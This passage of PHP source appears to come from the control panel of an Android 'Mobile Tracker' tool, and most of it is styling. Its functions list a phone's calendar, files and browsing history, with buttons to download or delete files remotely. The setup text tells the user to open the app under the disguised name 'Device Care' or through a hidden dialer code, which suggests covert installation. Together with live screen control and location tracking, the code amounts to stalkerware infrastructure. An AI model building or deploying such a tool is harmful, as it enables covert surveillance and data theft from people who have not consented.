                . '<td>' . htmlspecialchars((string) ($it['number'] ?? '—')) . '</td>'
                . '<td><span class="trk-badge neutral">' . htmlspecialchars(ucfirst((string) ($it['type'] ?? 'phone'))) . '</span></td></tr>';
        }

        return $html;
    }
}

if (! function_exists('trk_render_calendar_rows')) {
    function trk_render_calendar_rows(?array $snap): string
    {
        $items = is_array($snap['data']['items'] ?? null) ? $snap['data']['items'] : [];
        if (! $items) {
            return '<tr><td colspan="4" class="trk-muted" style="text-align:center; padding:1.2rem;">No calendar events synced yet. Tap Sync Calendar in Live Controls.</td></tr>';
        }
        $html = '';
        foreach ($items as $it) {
            $html .= '<tr><td><strong style="color:#fff;">' . htmlspecialchars((string) ($it['title'] ?? '—')) . '</strong>'
                . (! empty($it['description']) ? '<div class="trk-sub">' . htmlspecialchars((string) $it['description']) . '</div>' : '') . '</td>'
                . '<td>' . htmlspecialchars(! empty($it['all_day']) ? 'All day' : trk_fmt_ms($it['start'] ?? 0)) . '</td>'
                . '<td>' . htmlspecialchars(! empty($it['all_day']) ? '—' : trk_fmt_ms($it['end'] ?? 0)) . '</td>'
                . '<td>' . htmlspecialchars((string) ($it['location'] ?? '') ?: '—') . '</td></tr>';
        }

        return $html;
    }
}

if (! function_exists('trk_render_files_rows')) {
    function trk_render_files_rows(?array $snap): string
    {
        $items = is_array($snap['data']['items'] ?? null) ? $snap['data']['items'] : [];
        if (! $items) {
            return '<tr><td colspan="5" class="trk-muted" style="text-align:center; padding:1.2rem;">No files synced yet. Tap Sync Files in Live Controls.</td></tr>';
        }
        $html = '';
        foreach ($items as $it) {
            $size = (int) ($it['size'] ?? 0);
            $sizeTxt = $size >= 1048576 ? number_format($size / 1048576, 2) . ' MB' : ($size >= 1024 ? number_format($size / 1024, 1) . ' KB' : $size . ' B');
            $fid = (int) ($it['id'] ?? 0);
            $fpath = (string) ($it['path'] ?? '');
            $fmime = (string) ($it['mime'] ?? '');
            $fname = (string) ($it['name'] ?? '—');
            $html .= '<tr><td><strong style="color:#fff;">' . htmlspecialchars($fname) . '</strong></td>'
                . '<td class="trk-muted" style="font-family:monospace; font-size:0.74rem; word-break:break-all;">' . htmlspecialchars($fpath) . '</td>'
                . '<td>' . htmlspecialchars($sizeTxt) . '</td>'
                . '<td>' . htmlspecialchars(trk_fmt_ms($it['date'] ?? 0)) . '</td>'
                . '<td style="white-space:nowrap; text-align:right;">'
                . '<button type="button" class="trk-btn sm" onclick="trkFileAction(\'file_download\',' . $fid . ',' . htmlspecialchars(json_encode($fpath), ENT_QUOTES) . ',' . htmlspecialchars(json_encode($fmime), ENT_QUOTES) . ',' . htmlspecialchars(json_encode($fname), ENT_QUOTES) . ')"><i class="fas fa-download"></i></button> '
                . '<button type="button" class="trk-btn sm danger" onclick="trkFileAction(\'file_delete\',' . $fid . ',' . htmlspecialchars(json_encode($fpath), ENT_QUOTES) . ',' . htmlspecialchars(json_encode($fmime), ENT_QUOTES) . ',' . htmlspecialchars(json_encode($fname), ENT_QUOTES) . ')"><i class="fas fa-trash"></i></button>'
                . '</td></tr>';
        }

        return $html;
    }
}

if (! function_exists('trk_render_site_web_rows')) {
    function trk_render_site_web_rows(?array $snap): string
    {
        $data  = is_array($snap['data'] ?? null) ? $snap['data'] : [];
        $items = is_array($data['items'] ?? null) ? $data['items'] : [];
        if (! $items && ! empty($data['url'])) {
            $items = [['url' => $data['url'], 'title' => $data['title'] ?? '', 'app' => $data['app'] ?? '', 'time' => $data['time'] ?? 0]];
        }
        if (! $items) {
            return '<tr><td colspan="4" class="trk-muted" style="text-align:center; padding:1.2rem;">Waiting for browser activity... Open a website in Chrome on the phone.</td></tr>';
        }
        $html = '';
        foreach ($items as $it) {
            $url = (string) ($it['url'] ?? '');
            $link = $url !== '' ? '<a href="' . htmlspecialchars($url) . '" target="_blank" rel="noopener" style="color:var(--primary-light); text-decoration:none; word-break:break-all;">' . htmlspecialchars($url) . '</a>' : '—';
            $html .= '<tr><td>' . $link . '</td>'
                . '<td>' . htmlspecialchars((string) ($it['title'] ?? '') ?: '—') . '</td>'
                . '<td>' . htmlspecialchars((string) ($it['app'] ?? '') ?: 'Browser') . '</td>'
                . '<td>' . htmlspecialchars(trk_fmt_ms($it['time'] ?? 0)) . '</td></tr>';
        }

        return $html;
    }
}

require_once dirname(__DIR__) . '/includes/header.php';
?>

<style>
    @keyframes trkFadeIn {
        from { opacity: 0; transform: translateY(4px); }
        to { opacity: 1; transform: translateY(0); }
    }
    .trk-wrap { display: flex; flex-direction: column; gap: 1.35rem; width: 100%; max-width: 100%; }
    .trk-header {
        display: flex; justify-content: space-between; align-items: center; gap: 1rem; flex-wrap: wrap;
        padding: 1.15rem 1.35rem; border-radius: 16px;
        background: linear-gradient(135deg, rgba(99,102,241,0.10), rgba(15,23,42,0.88) 55%, rgba(14,165,233,0.06));
        border: 1px solid rgba(148,163,184,0.16);
        box-shadow: 0 10px 28px rgba(0,0,0,0.24);
    }
    .trk-header h1 { font-size: 1.65rem; font-weight: 800; color: #f8fafc; margin: 0; letter-spacing: -0.4px; }
    .trk-header p { color: #94a3b8; margin: 3px 0 0 0; font-size: 0.84rem; }
    .trk-eyebrow { font-size: 0.68rem; color: #818cf8; font-weight: 700; letter-spacing: 1.8px; text-transform: uppercase; margin: 0 0 3px 0; }
    .trk-card {
        background: linear-gradient(180deg, rgba(15,23,42,0.92), rgba(11,18,32,0.96));
        border: 1px solid rgba(148,163,184,0.15);
        border-radius: 16px; padding: 1.3rem 1.4rem;
        box-shadow: 0 8px 24px rgba(0,0,0,0.26);
        min-width: 0; transition: border-color 0.18s ease, box-shadow 0.18s ease;
    }
    .trk-card:hover { border-color: rgba(129,140,248,0.28); }
    .trk-card h3 {
        font-size: 0.96rem; font-weight: 700; color: #f8fafc; margin: 0 0 0.95rem 0;
        display: flex; align-items: center; gap: 9px; flex-wrap: wrap;
        padding-bottom: 0.7rem; border-bottom: 1px solid rgba(148,163,184,0.12);
    }
    .trk-card h3 i { color: #818cf8; }
    .trk-stats { display: grid; grid-template-columns: repeat(4, minmax(0, 1fr)); gap: 1rem; }
    .trk-stat {
        background: linear-gradient(180deg, rgba(15,23,42,0.92), rgba(11,18,32,0.96));
        border: 1px solid rgba(148,163,184,0.15); border-radius: 16px;
        padding: 1.15rem 1.25rem; display: flex; align-items: center; gap: 1rem;
        box-shadow: 0 6px 20px rgba(0,0,0,0.22);
        transition: transform 0.18s ease, border-color 0.18s ease;
    }
    .trk-stat:hover { transform: translateY(-2px); border-color: rgba(129,140,248,0.35); }
    .trk-stat-icon { width: 46px; height: 46px; border-radius: 13px; display: flex; align-items: center; justify-content: center; font-size: 1.15rem; flex-shrink: 0; }
    .trk-stat-icon.blue { background: rgba(var(--primary-rgb), 0.16); color: #818cf8; box-shadow: inset 0 0 0 1px rgba(129,140,248,0.25); }
    .trk-stat-icon.green { background: rgba(var(--success-rgb), 0.16); color: var(--success); box-shadow: inset 0 0 0 1px rgba(var(--success-rgb),0.25); }
    .trk-stat-icon.gray { background: rgba(var(--text-muted-rgb), 0.14); color: #94a3b8; box-shadow: inset 0 0 0 1px rgba(148,163,184,0.2); }
    .trk-stat-icon.amber { background: rgba(var(--warning-rgb), 0.16); color: var(--warning); box-shadow: inset 0 0 0 1px rgba(var(--warning-rgb),0.25); }
    .trk-stat-val { font-size: 1.65rem; font-weight: 800; color: #f8fafc; line-height: 1.1; font-variant-numeric: tabular-nums; }
    .trk-stat-lbl { font-size: 0.7rem; text-transform: uppercase; letter-spacing: 0.9px; color: #94a3b8; font-weight: 700; margin-top: 3px; }
    .trk-badge { display: inline-flex; align-items: center; gap: 5px; padding: 3px 10px; border-radius: 999px; font-size: 0.7rem; font-weight: 700; letter-spacing: 0.3px; white-space: nowrap; }
    .trk-badge.online { background: rgba(var(--success-rgb), 0.15); color: var(--success); border: 1px solid rgba(var(--success-rgb),0.28); }
    .trk-badge.offline { background: rgba(148,163,184,0.12); color: #94a3b8; border: 1px solid rgba(148,163,184,0.2); }
    .trk-badge.pending { background: rgba(var(--warning-rgb), 0.15); color: var(--warning); border: 1px solid rgba(var(--warning-rgb),0.28); }
    .trk-badge.sent { background: rgba(var(--info-rgb), 0.15); color: var(--info); border: 1px solid rgba(var(--info-rgb),0.28); }
    .trk-badge.completed { background: rgba(var(--success-rgb), 0.15); color: var(--success); border: 1px solid rgba(var(--success-rgb),0.28); }
    .trk-badge.failed { background: rgba(var(--danger-rgb), 0.15); color: var(--danger); border: 1px solid rgba(var(--danger-rgb),0.28); }
    .trk-badge.neutral { background: rgba(var(--primary-rgb), 0.15); color: #a5b4fc; border: 1px solid rgba(129,140,248,0.28); }
    .trk-badge.danger { background: rgba(var(--danger-rgb), 0.15); color: var(--danger); border: 1px solid rgba(var(--danger-rgb),0.28); }
    .trk-dot { width: 7px; height: 7px; border-radius: 50%; background: currentColor; display: inline-block; }
    .trk-table-wrap {
        overflow-x: auto; border: 1px solid rgba(148,163,184,0.12);
        border-radius: 12px; background: rgba(2,6,23,0.45);
        scrollbar-width: thin; scrollbar-color: rgba(129,140,248,0.5) transparent;
    }
    .trk-table { width: 100%; border-collapse: collapse; font-size: 0.83rem; }
    .trk-table th {
        text-align: left; font-size: 0.68rem; text-transform: uppercase; letter-spacing: 0.85px;
        color: #94a3b8; font-weight: 700; padding: 0.7rem 0.85rem;
        background: rgba(15,23,42,0.92); border-bottom: 1px solid rgba(148,163,184,0.15);
        white-space: nowrap; position: sticky; top: 0; z-index: 2;
    }
    .trk-table td { padding: 0.72rem 0.85rem; border-bottom: 1px solid rgba(148,163,184,0.08); color: #e2e8f0; vertical-align: middle; }
    .trk-table tr:last-child td { border-bottom: none; }
    .trk-table tbody tr:hover td { background: rgba(99,102,241,0.07); }
    .trk-dev-name { font-weight: 700; color: #f8fafc; display: flex; align-items: center; gap: 10px; }
    .trk-dev-icon { width: 38px; height: 38px; border-radius: 11px; background: rgba(var(--primary-rgb), 0.16); color: #818cf8; display: flex; align-items: center; justify-content: center; flex-shrink: 0; border: 1px solid rgba(129,140,248,0.22); }
    .trk-sub { font-size: 0.73rem; color: #94a3b8; }
    .trk-btn {
        display: inline-flex; align-items: center; justify-content: center; gap: 7px;
        padding: 8px 14px; border-radius: 10px; font-weight: 600; font-size: 0.82rem;
        cursor: pointer; border: 1px solid rgba(148,163,184,0.2);
        background: rgba(30,41,59,0.75); color: #f1f5f9; text-decoration: none;
        transition: all 0.16s ease; white-space: nowrap;
    }
    .trk-btn:hover { border-color: #818cf8; color: #fff; background: rgba(51,65,85,0.85); transform: translateY(-1px); }
    .trk-btn.primary { background: linear-gradient(135deg, #6366f1, #4f46e5); border-color: rgba(129,140,248,0.45); color: #fff; box-shadow: 0 4px 12px rgba(79,70,229,0.28); }
    .trk-btn.primary:hover { background: linear-gradient(135deg, #818cf8, #6366f1); border-color: #a5b4fc; }
    .trk-btn.success { background: rgba(var(--success-rgb), 0.15); border-color: rgba(var(--success-rgb), 0.32); color: var(--success); }
    .trk-btn.danger { background: rgba(var(--danger-rgb), 0.13); border-color: rgba(var(--danger-rgb), 0.32); color: var(--danger); }
    .trk-btn.danger:hover { background: var(--danger); color: #fff; border-color: var(--danger); }
    .trk-btn.sm { padding: 6px 11px; font-size: 0.76rem; border-radius: 8px; }
    .trk-btn:disabled { opacity: 0.5; cursor: not-allowed; transform: none; }
    .trk-grid-2 { display: grid; grid-template-columns: repeat(2, minmax(0, 1fr)); gap: 1.25rem; width: 100%; }
    .trk-grid-2.trk-grid-single { grid-template-columns: minmax(0, 1fr); }
    .trk-span-full { grid-column: 1 / -1 !important; }
    .trk-key-box { display: flex; gap: 8px; align-items: center; flex-wrap: wrap; }
    .trk-key { flex: 1; min-width: 180px; font-family: ui-monospace, SFMono-Regular, Menlo, Consolas, monospace; font-size: 0.95rem; font-weight: 700; color: #a5b4fc; background: rgba(2,6,23,0.6); border: 1px dashed rgba(129,140,248,0.45); border-radius: 10px; padding: 10px 12px; letter-spacing: 0.5px; word-break: break-all; }
    .trk-guide { margin: 0; padding-left: 1.15rem; color: #cbd5e1; font-size: 0.84rem; line-height: 1.75; }
    .trk-guide code, .trk-code { background: rgba(2,6,23,0.65); border: 1px solid rgba(148,163,184,0.2); border-radius: 6px; padding: 2px 6px; font-size: 0.77rem; color: #38bdf8; word-break: break-all; }
    .trk-muted { color: #94a3b8; }
    .trk-empty { text-align: center; padding: 2.5rem 1rem; color: #94a3b8; }
    .trk-empty i { font-size: 2.2rem; color: rgba(148,163,184,0.35); margin-bottom: 0.75rem; display: block; }
    .trk-alert { padding: 0.85rem 1.1rem; border-radius: 12px; font-size: 0.85rem; font-weight: 600; display: flex; align-items: center; gap: 9px; }
    .trk-alert.success { background: rgba(var(--success-rgb), 0.12); border: 1px solid rgba(var(--success-rgb), 0.25); color: var(--success); }
    .trk-alert.error { background: rgba(var(--danger-rgb), 0.12); border: 1px solid rgba(var(--danger-rgb), 0.25); color: var(--danger); }
    .trk-input, .trk-select, .trk-textarea { width: 100%; background: rgba(2,6,23,0.6); border: 1px solid rgba(148,163,184,0.22); border-radius: 10px; padding: 9px 12px; color: #f8fafc; font-size: 0.84rem; outline: none; transition: border-color 0.16s ease, box-shadow 0.16s ease; }
    .trk-input:focus, .trk-select:focus, .trk-textarea:focus { border-color: #818cf8; box-shadow: 0 0 0 3px rgba(99,102,241,0.2); }
    .trk-label { display: block; font-size: 0.68rem; font-weight: 700; text-transform: uppercase; letter-spacing: 0.9px; color: #94a3b8; margin: 0 0 5px 0; }
    .trk-manage-layout { display: grid; grid-template-columns: 248px minmax(0, 1fr); gap: 1.25rem; align-items: start; width: 100%; }
    .trk-cmd-sidebar { position: sticky; top: 1rem; padding: 1.05rem; }
    .trk-cmd-sidebar h3 { margin-bottom: 0.35rem; padding-bottom: 0.6rem; }
    .trk-menu-list { display: flex; flex-direction: column; gap: 0.45rem; }
    .trk-menu-group { border: 1px solid rgba(148,163,184,0.14); border-radius: 11px; background: rgba(2,6,23,0.35); overflow: hidden; }
    .trk-menu-group > summary { list-style: none; display: flex; align-items: center; gap: 9px; padding: 9px 11px; cursor: pointer; font-weight: 700; font-size: 0.8rem; color: #f1f5f9; user-select: none; transition: background 0.15s ease; }
    .trk-menu-group > summary::-webkit-details-marker { display: none; }
    .trk-menu-group > summary > i:first-child { color: #818cf8; width: 18px; text-align: center; flex-shrink: 0; }
    .trk-menu-group > summary:hover { background: rgba(99,102,241,0.12); }
    .trk-menu-chev { margin-left: auto; font-size: 0.7rem; color: #94a3b8; transition: transform 0.18s ease; }
    .trk-menu-group[open] .trk-menu-chev { transform: rotate(180deg); }
    .trk-submenu { display: flex; flex-direction: column; gap: 0.35rem; padding: 0.2rem 0.5rem 0.55rem 0.5rem; }
    .trk-action-btn { display: flex; flex-direction: row; align-items: center; justify-content: flex-start; gap: 9px; padding: 8px 10px; border-radius: 9px; background: rgba(30,41,59,0.55); border: 1px solid rgba(148,163,184,0.14); color: #e2e8f0; font-weight: 600; font-size: 0.79rem; cursor: pointer; transition: all 0.16s ease; text-align: left; width: 100%; }
    .trk-action-btn i { font-size: 0.9rem; color: #818cf8; width: 18px; text-align: center; flex-shrink: 0; }
    .trk-action-btn:hover { border-color: #818cf8; color: #fff; transform: translateX(2px); background: rgba(99,102,241,0.14); }
    .trk-action-btn.danger { border-color: rgba(var(--danger-rgb), 0.32); }
    .trk-action-btn.danger i { color: var(--danger); }
    .trk-action-btn.danger:hover { background: rgba(var(--danger-rgb), 0.16); border-color: var(--danger); }
    .trk-action-btn:disabled { opacity: 0.5; cursor: wait; transform: none; }
    .trk-manage-main { display: flex; flex-direction: column; gap: 1.25rem; min-width: 0; width: 100%; }
    .trk-manage-main .trk-card:not(.trk-dash-hidden) { animation: trkFadeIn 0.18s ease; }
    .trk-live-wrap { position: relative; background: #020617; border: 1px solid rgba(148,163,184,0.18); border-radius: 12px; overflow: hidden; min-height: 240px; display: flex; align-items: center; justify-content: center; }
    .trk-live-wrap img { display: block; max-width: 100%; max-height: 70vh; width: auto; height: auto; cursor: crosshair; margin: 0 auto; }
    .trk-live-empty { display: flex; flex-direction: column; align-items: center; justify-content: center; gap: 8px; padding: 2.2rem 1rem; color: #94a3b8; font-size: 0.85rem; text-align: center; }
    .trk-live-empty i { font-size: 2rem; color: rgba(148,163,184,0.35); }
    .trk-live-controls { display: flex; align-items: center; gap: 8px; flex-wrap: wrap; margin-top: 0.75rem; }
    .trk-snap-tabs { display: flex; gap: 7px; flex-wrap: wrap; margin-bottom: 0.9rem; padding: 0.4rem; background: rgba(2,6,23,0.45); border: 1px solid rgba(148,163,184,0.12); border-radius: 12px; }
    .trk-snap-tab { display: inline-flex; align-items: center; gap: 6px; padding: 7px 12px; border-radius: 9px; background: transparent; border: 1px solid transparent; color: #94a3b8; font-weight: 600; font-size: 0.79rem; cursor: pointer; transition: all 0.16s ease; }
    .trk-snap-tab:hover { color: #fff; background: rgba(148,163,184,0.1); }
    .trk-snap-tab.active { background: linear-gradient(135deg, rgba(99,102,241,0.28), rgba(79,70,229,0.22)); border-color: rgba(129,140,248,0.48); color: #fff; }
    .trk-snap-tab .cnt { font-size: 0.69rem; color: #cbd5e1; font-weight: 700; }
    .trk-chat-line { background: rgba(2,6,23,0.55); border: 1px solid rgba(148,163,184,0.14); border-radius: 9px; padding: 7px 10px; font-size: 0.81rem; color: #e2e8f0; white-space: pre-wrap; word-break: break-word; }
    .trk-map-wrap { position: relative; height: 370px; border-radius: 12px; overflow: hidden; border: 1px solid rgba(148,163,184,0.16); background: #020617; }
    #trackerMap { width: 100%; height: 100%; z-index: 1; }
    .trk-map-empty { position: absolute; inset: 0; display: flex; flex-direction: column; align-items: center; justify-content: center; gap: 8px; color: #94a3b8; font-size: 0.85rem; z-index: 2; background: rgba(2,6,23,0.92); text-align: center; padding: 1rem; }
    .trk-map-empty i { font-size: 2rem; color: rgba(148,163,184,0.35); }
    .trk-media-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(158px, 1fr)); gap: 0.85rem; }
    .trk-media-item { border: 1px solid rgba(148,163,184,0.16); border-radius: 12px; overflow: hidden; background: rgba(2,6,23,0.6); position: relative; transition: border-color 0.15s ease, transform 0.15s ease, box-shadow 0.15s ease; }
    .trk-media-item:hover { border-color: rgba(129,140,248,0.45); transform: translateY(-2px); }
    .trk-media-item.selected { border-color: #6366f1; box-shadow: 0 0 0 2px rgba(99,102,241,0.4); }
    .trk-media-check { position: absolute; top: 8px; left: 8px; z-index: 2; width: 20px; height: 20px; border-radius: 6px; background: rgba(15, 23, 42, 0.82); border: 1px solid rgba(255,255,255,0.28); display: flex; align-items: center; justify-content: center; cursor: pointer; }
    .trk-media-check input { width: 14px; height: 14px; cursor: pointer; accent-color: var(--primary); margin: 0; }
    .trk-media-toolbar { display: flex; gap: 0.45rem; flex-wrap: wrap; align-items: center; margin-left: auto; }
    .trk-media-item img { width: 100%; height: 124px; object-fit: cover; display: block; cursor: zoom-in; background: #000; }
    .trk-media-meta { padding: 7px 9px; display: flex; align-items: center; justify-content: space-between; gap: 6px; }
    .trk-media-meta span { font-size: 0.68rem; color: #94a3b8; }
    .trk-media-del { background: rgba(var(--danger-rgb), 0.14); border: none; color: var(--danger); width: 24px; height: 24px; border-radius: 7px; cursor: pointer; display: inline-flex; align-items: center; justify-content: center; font-size: 0.72rem; }
    .trk-media-del:hover { background: var(--danger); color: #fff; }
    .trk-info-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(185px, 1fr)); gap: 0.8rem; }
    .trk-info-item { background: rgba(2,6,23,0.52); border: 1px solid rgba(148,163,184,0.14); border-radius: 11px; padding: 0.75rem 0.9rem; }
    .trk-info-item .k { font-size: 0.65rem; text-transform: uppercase; letter-spacing: 0.8px; color: #94a3b8; font-weight: 700; margin-bottom: 3px; }
    .trk-info-item .v { font-size: 0.85rem; color: #f8fafc; font-weight: 600; word-break: break-word; }
    .trk-dev-head { display: flex; align-items: center; gap: 1rem; flex-wrap: wrap; }
    .trk-dev-avatar { width: 52px; height: 52px; border-radius: 15px; background: linear-gradient(135deg, rgba(99,102,241,0.25), rgba(14,165,233,0.18)); border: 1px solid rgba(129,140,248,0.35); color: #a5b4fc; display: flex; align-items: center; justify-content: center; font-size: 1.35rem; flex-shrink: 0; }
    .trk-result-cell { max-width: 340px; font-size: 0.76rem; color: #94a3b8; word-break: break-word; }
    .trk-toast-inline { position: fixed; right: 22px; bottom: 22px; z-index: 99999; padding: 12px 16px; border-radius: 12px; font-size: 0.85rem; font-weight: 600; box-shadow: 0 12px 30px rgba(0,0,0,0.45); display: none; align-items: center; gap: 8px; max-width: 360px; }
    .trk-toast-inline.ok { background: #0d2b22; border: 1px solid rgba(var(--success-rgb), 0.4); color: var(--success); }
    .trk-toast-inline.err { background: #2b0d16; border: 1px solid rgba(var(--danger-rgb), 0.4); color: var(--danger); }
    @media (max-width: 1100px) {
        .trk-grid-2 { grid-template-columns: minmax(0, 1fr); }
    }
    @media (max-width: 992px) {
        .trk-stats { grid-template-columns: repeat(2, minmax(0, 1fr)); }
        .trk-manage-layout { grid-template-columns: minmax(0, 1fr); }
        .trk-cmd-sidebar { position: static; }
        .trk-submenu { display: grid; grid-template-columns: repeat(auto-fill, minmax(150px, 1fr)); }
    }
    @media (max-width: 576px) {
        .trk-stats { grid-template-columns: 1fr; }
        .trk-header { padding: 1rem; }
        .trk-header h1 { font-size: 1.4rem; }
    }
</style>

<div class="main-content">
<div class="trk-wrap">

<?php if (! $device): ?>

    <!-- ================= LIST VIEW ================= -->
    <div class="trk-header">
        <div>
            <p class="trk-eyebrow">Security // Device Management</p>
            <h1>Mobile Tracker</h1>
            <p>Track your Android phones, view live location and battery, and control them live from one place.</p>
        </div>
        <div style="display:flex; gap:8px; flex-wrap:wrap;">
            <button type="button" class="trk-btn" id="trkRefreshList"><i class="fas fa-rotate"></i> Refresh</button>
            <?php if ($apkExists): ?>
                <a href="<?php echo htmlspecialchars($apkUrl); ?>" class="trk-btn primary" download><i class="fas fa-download"></i> Download APK</a>
                <button type="button" class="trk-btn" data-copy-apk-link data-apk-url="<?php echo htmlspecialchars($apkUrl); ?>"><i class="fas fa-link"></i> Copy Link</button>
            <?php endif; ?>
        </div>
    </div>

    <?php if ($message !== ''): ?>
        <div class="trk-alert success"><i class="fas fa-circle-check"></i> <?php echo htmlspecialchars($message); ?></div>
    <?php elseif ($error !== ''): ?>
        <div class="trk-alert error"><i class="fas fa-circle-exclamation"></i> <?php echo htmlspecialchars($error); ?></div>
    <?php endif; ?>

    <div class="trk-stats">
        <div class="trk-stat">
            <div class="trk-stat-icon blue"><i class="fas fa-mobile-screen-button"></i></div>
            <div><div class="trk-stat-val" id="statTotal"><?php echo (int) $stats['total']; ?></div><div class="trk-stat-lbl">Total Devices</div></div>
        </div>
        <div class="trk-stat">
            <div class="trk-stat-icon green"><i class="fas fa-wifi"></i></div>
            <div><div class="trk-stat-val" id="statOnline"><?php echo (int) $stats['online']; ?></div><div class="trk-stat-lbl">Online Now</div></div>
        </div>
        <div class="trk-stat">
            <div class="trk-stat-icon gray"><i class="fas fa-plug-circle-xmark"></i></div>
            <div><div class="trk-stat-val" id="statOffline"><?php echo (int) $stats['offline']; ?></div><div class="trk-stat-lbl">Offline</div></div>
        </div>
        <div class="trk-stat">
            <div class="trk-stat-icon amber"><i class="fas fa-hourglass-half"></i></div>
            <div><div class="trk-stat-val" id="statPending"><?php echo (int) $stats['pending']; ?></div><div class="trk-stat-lbl">Pending Actions</div></div>
        </div>
    </div>

    <div class="trk-card">
        <h3><i class="fas fa-list"></i> Connected Devices</h3>
        <div class="trk-table-wrap">
            <table class="trk-table">
                <thead>
                    <tr>
                        <th>Device</th>
                        <th>Status</th>
                        <th>Battery</th>
                        <th>Last Seen</th>
                        <th>Last Location</th>
                        <th style="text-align:right;">Action</th>
                    </tr>
                </thead>
                <tbody id="trkDevicesBody">
                <?php if (! $devices): ?>
                    <tr>
                        <td colspan="6">
                            <div class="trk-empty">
                                <i class="fas fa-mobile-screen-button"></i>
                                <strong style="color:#fff; display:block; margin-bottom:4px;">No devices connected yet</strong>
                                Install the Mobile Tracker APK on your phone and open <strong>Device Care</strong> from the app drawer (or dial <code class="trk-code">*#*#4726#*#*</code>). It will auto-connect using the enrollment key below.
                            </div>
                        </td>
                    </tr>
                <?php else: ?>
                    <?php foreach ($devices as $d): ?>
                        <tr>
                            <td>
                                <div class="trk-dev-name">
                                    <span class="trk-dev-icon"><i class="fas fa-mobile-screen"></i></span>
                                    <div>
                                        <div><?php echo htmlspecialchars($d['name'] ?: 'Android Device'); ?></div>
                                        <div class="trk-sub"><?php echo htmlspecialchars(trim(($d['manufacturer'] ?: '') . ' ' . ($d['model'] ?: '')) ?: 'Unknown model'); ?><?php echo $d['android_version'] !== '' ? ' · Android ' . htmlspecialchars($d['android_version']) : ''; ?></div>
                                    </div>
                                </div>
                            </td>
                            <td>
                                <span class="trk-badge <?php echo $d['online'] ? 'online' : 'offline'; ?>"><span class="trk-dot"></span><?php echo $d['online'] ? 'Online' : 'Offline'; ?></span>
                                <?php if ($d['status'] !== 'active'): ?><span class="trk-badge danger" style="margin-left:4px;">Disabled</span><?php endif; ?>
                            </td>
                            <td>
                                <?php if ($d['battery'] !== null): ?>
                                    <i class="fas <?php echo $d['is_charging'] ? 'fa-bolt' : ($d['battery'] <= 20 ? 'fa-battery-quarter' : 'fa-battery-three-quarters'); ?>" style="color:<?php echo $d['battery'] <= 20 && ! $d['is_charging'] ? 'var(--danger)' : 'var(--success)'; ?>;"></i>
                                    <?php echo (int) $d['battery']; ?>%<?php echo $d['is_charging'] ? ' · charging' : ''; ?>
                                <?php else: ?><span class="trk-muted">—</span><?php endif; ?>
                            </td>
                            <td>
                                <div><?php echo htmlspecialchars(tracker_time_ago($d['last_seen_at'])); ?></div>
                                <div class="trk-sub"><?php echo htmlspecialchars(tracker_format_dt($d['last_seen_at'])); ?></div>
                            </td>
                            <td>
                                <?php if ($d['last_lat'] !== null && $d['last_lng'] !== null): ?>
                                    <div><?php echo number_format($d['last_lat'], 5); ?>, <?php echo number_format($d['last_lng'], 5); ?></div>
                                    <div class="trk-sub"><?php echo htmlspecialchars(tracker_time_ago($d['last_location_at'])); ?></div>
                                <?php else: ?><span class="trk-muted">No location yet</span><?php endif; ?>
                            </td>
                            <td style="text-align:right;">
                                <div style="display:inline-flex; gap:6px; align-items:center; justify-content:flex-end;">
                                    <a href="mobile_tracker.php?id=<?php echo (int) $d['id']; ?>" class="trk-btn primary sm"><i class="fas fa-sliders"></i> Manage</a>
                                    <button type="button" class="trk-btn danger sm" data-device-delete="<?php echo (int) $d['id']; ?>" data-device-name="<?php echo htmlspecialchars($d['name'] ?: 'Android Device'); ?>" title="Delete device"><i class="fas fa-trash"></i> Delete</button>
                                </div>
                            </td>
                        </tr>
                    <?php endforeach; ?>
                <?php endif; ?>
                </tbody>
            </table>
        </div>
    </div>

    <div class="trk-grid-2">
        <div class="trk-card">
            <h3><i class="fas fa-key"></i> Auto-Connect Enrollment Key</h3>
            <p class="trk-muted" style="font-size:0.84rem; margin:0 0 0.85rem 0;">The APK auto-registers using this key — no manual pairing code needed. Keep it in sync with the APK build.</p>
            <div class="trk-key-box">
                <div class="trk-key" id="trkEnrollKey"><?php echo htmlspecialchars($enrollKey); ?></div>
                <button type="button" class="trk-btn sm" id="trkCopyKey"><i class="fas fa-copy"></i> Copy</button>
            </div>
            <form method="POST" style="margin-top:0.9rem; display:flex; gap:8px; flex-wrap:wrap; align-items:flex-end;">
                <input type="hidden" name="action" value="save_enroll_key">
                <div style="flex:1; min-width:180px;">
                    <label class="trk-label">Set Custom Key</label>
                    <input type="text" name="enroll_key" class="trk-input" value="<?php echo htmlspecialchars($enrollKey); ?>" pattern="[A-Za-z0-9\-_]{8,64}" required>
                </div>
                <button type="submit" class="trk-btn"><i class="fas fa-floppy-disk"></i> Save</button>
            </form>
            <form method="POST" style="margin-top:0.75rem;" onsubmit="return confirm('Generate a new enrollment key? The current APK will stop auto-registering until rebuilt with the new key.');">
                <input type="hidden" name="action" value="regenerate_key">
                <button type="submit" class="trk-btn sm"><i class="fas fa-arrows-rotate"></i> Regenerate Key</button>
            </form>
        </div>

        <div class="trk-card">
            <h3><i class="fas fa-mobile-screen-button"></i> APK &amp; Setup Guide</h3>
            <?php if ($apkExists): ?>
                <div style="display:flex; align-items:center; justify-content:space-between; gap:10px; flex-wrap:wrap; background:var(--bg-input); border:1px solid var(--border-color); border-radius:10px; padding:0.8rem 0.95rem; margin-bottom:0.9rem;">
                    <div>
                        <div style="font-weight:700; color:#fff; font-size:0.88rem;"><i class="fas fa-file-arrow-down" style="color:var(--primary-light);"></i> mobile-tracker.apk</div>
                        <div class="trk-sub"><?php echo number_format($apkSize / 1048576, 2); ?> MB · Updated <?php echo htmlspecialchars($apkMtime); ?></div>
                    </div>
                    <div style="display:flex; gap:8px; flex-wrap:wrap; align-items:center;">
                        <a href="<?php echo htmlspecialchars($apkUrl); ?>" class="trk-btn primary sm" download><i class="fas fa-download"></i> Download</a>
                        <button type="button" class="trk-btn sm" data-copy-apk-link data-apk-url="<?php echo htmlspecialchars($apkUrl); ?>"><i class="fas fa-link"></i> Copy Link</button>
                    </div>
                </div>
            <?php else: ?>
                <div class="trk-alert" style="margin-bottom:0.9rem; background:var(--bg-input); border:1px solid var(--border-color); color:var(--text-secondary);"><i class="fas fa-circle-info"></i> No APK uploaded yet. Build it locally and upload <code class="trk-code">public/downloads/mobile-tracker.apk</code>.</div>
            <?php endif; ?>

